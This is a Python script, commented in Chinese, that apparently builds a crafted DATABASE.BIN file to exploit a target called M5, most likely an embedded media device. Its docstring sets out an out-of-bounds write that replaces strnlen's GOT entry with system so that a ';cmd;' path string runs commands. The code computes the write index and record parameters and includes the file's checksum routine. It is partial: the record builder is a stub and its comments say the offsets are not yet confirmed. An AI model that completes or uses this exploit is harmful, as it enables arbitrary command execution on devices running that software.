#!/usr/bin/env python3
"""构造 M5 攻击 DATABASE.BIN（10 MiB）。

链路（TARGETS §4 修订版，写字段=0x1d8，触发=0xd1）：
  repair → Select(电影记录) → GetRecordInfo(0xd1=真 MP4+内嵌NRT) → [0x2de=0 跳过 stillplay]
  → [0x71c=0 跳过 187830] → sidb::Update → ConvRecordInfo2RecordStructure:
    0x3e5=0 跳过 → 0x2de=0 跳过 → 0x1d7=1: sub_1f2a78(0x1d8="A:/\x98\x25\x65\xf7\x7f")
      → strnlen(真) → SearchStringRecord 失败 → CreateStringRecord →
        写 6B+ NUL 到 pool+0x10000+(u32)(idx*R)+10 = strnlen@got-1 ⇒ strnlen@got = system
    → 0xd0=1: sub_1f2a78(0xd1="A:/...;cmd;.MP4") → strnlen = system(完整路径) ⇒ ;cmd 执行

参数选择：
  R (recsize) 取奇数 413：idx = T * R^-1 mod 2^32（mul w 回绕，任意奇 R 都有解）
  count = ((idx>>6)+1)*64  （FindNextIndex 词模绕行条件：count>>6 > idx>>6）
  hint  = idx             （扫描起点=目标词+目标位，全零词 ⇒ 首个空闲位即 idx）
"""
import argparse, struct, sys

MAGIC = bytes.fromhex("9c0cdd8b900254017f91efcaebe3df05")
FILESIZE = 0xA00000
MOD_HDR = 4294967291
MOD_REC = 0xFFF1
OFF_VER, OFF_SIZE, OFF_RECSIZE, OFF_PAYLOAD, OFF_STRBLK, OFF_BINBLK, OFF_ARRBLK, OFF_COUNT = \
    0x28, 0x2C, 0x30, 0x34, 0x38, 0x3C, 0x40, 0x44
BITMAP, CHUNK_CK, HINT, REC_BASE = 0x4000, 0x7C00, 0x7C44, 0x10000
CK0, CK1, CK2, CK3 = 0x3FFC, 0x7FFC, 0xBFFC, 0xFFFC

def calc_checksum(buf, off=0, length=None):
    if length is None: length = len(buf) - off
    m = memoryview(buf)[off:off+length]
    total = 0
    for i in range(length >> 3):
        total = (total + int.from_bytes(m[i*8:i*8+8], "little")) & 0xFFFFFFFFFFFFFFFF
    rem = length & 7
    if rem:
        total = (total + int.from_bytes(bytes(m[(length>>3)*8:]), "little")) & 0xFFFFFFFFFFFFFFFF
    return total

def movie_record(path_idx_main, path_idx_cmd, content_type=4):
    """type-2 电影记录（M5 ConvRecordStructure2RecordInfo movie 分支的精确字段）。
    a3 = 记录基址（含 10B 头）；数据区 = a3+10，解析器偏移均相对 a3。"""
    rec = bytearray(0x5e + 10)   # 结构 ~0x5e + 头 10
    rec[0] = 2                    # type=2（主记录；type 是低 4bit，&0xf）
    rec[1] = content_type         # ★ a3[7]... 注意：a3=基址时 a3[7] 是 next 的高字节——
                                  # 见下方 CONV 偏移表：解析器读的是 基址+10 的 [7]？
    return rec

# 解析器字段（相对 a3=记录基址，来自 Conv2RecordInfo.c 原文）：
#   a3[7]&0xf   contentType（=4 电影）
#   a3[6]>>3    → recordInfo+0x722（repair 门）
#   u16@a3[0x50] + a3[0x5c]bit0 → 0xd0/0xd1 主 MP4 路径索引
#   u16@a3[0x52] + a3[0x5c]bit1 → 0x1d7/0x1d8（写字段）
#   u16@a3[0x54] + a3[0x5c]bit2 → 0x2de/0x2df（不设）
#   u16@a3[0x56] + a3[0x5c]bit3 → 0x3e5/0x3e6（不设）
# 注意：a3 是 Select 传入的记录基址；上面 A7C2 真机记录 dump 显示
#   +0: type, +4: next, +8: len<<1|1, +10: data —— 与 gen_db 一致，
#   而解析器 a3[6]/a3[7] 对应 data[+10] 区的第 6/7 字节？→ 需 harness 实测对齐！

def inv_mod32(a):
    return pow(a, -1, 1 << 32)

def plan(delta, r=413):
    T = (delta + 0x42d4b0 - 1 - 0x10000 - 10) & 0xFFFFFFFF   # idx*R ≡ T (mod 2^32)
    idx = (T * inv_mod32(r)) & 0xFFFFFFFF
    count = ((idx >> 6) + 1) * 64
    assert count > idx and (count >> 6) > (idx >> 6)
    assert (idx * r) & 0xFFFFFFFF == T
    return T, idx, count

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--delta", default="0x61de8000")
    ap.add_argument("--out", default="DATABASE.BIN")
    a = ap.parse_args()
    delta = int(a.delta, 0)
    T, idx, count = plan(delta)
    print(f"delta={delta:#x} T={T:#x} idx={idx} R=413 count={count}")
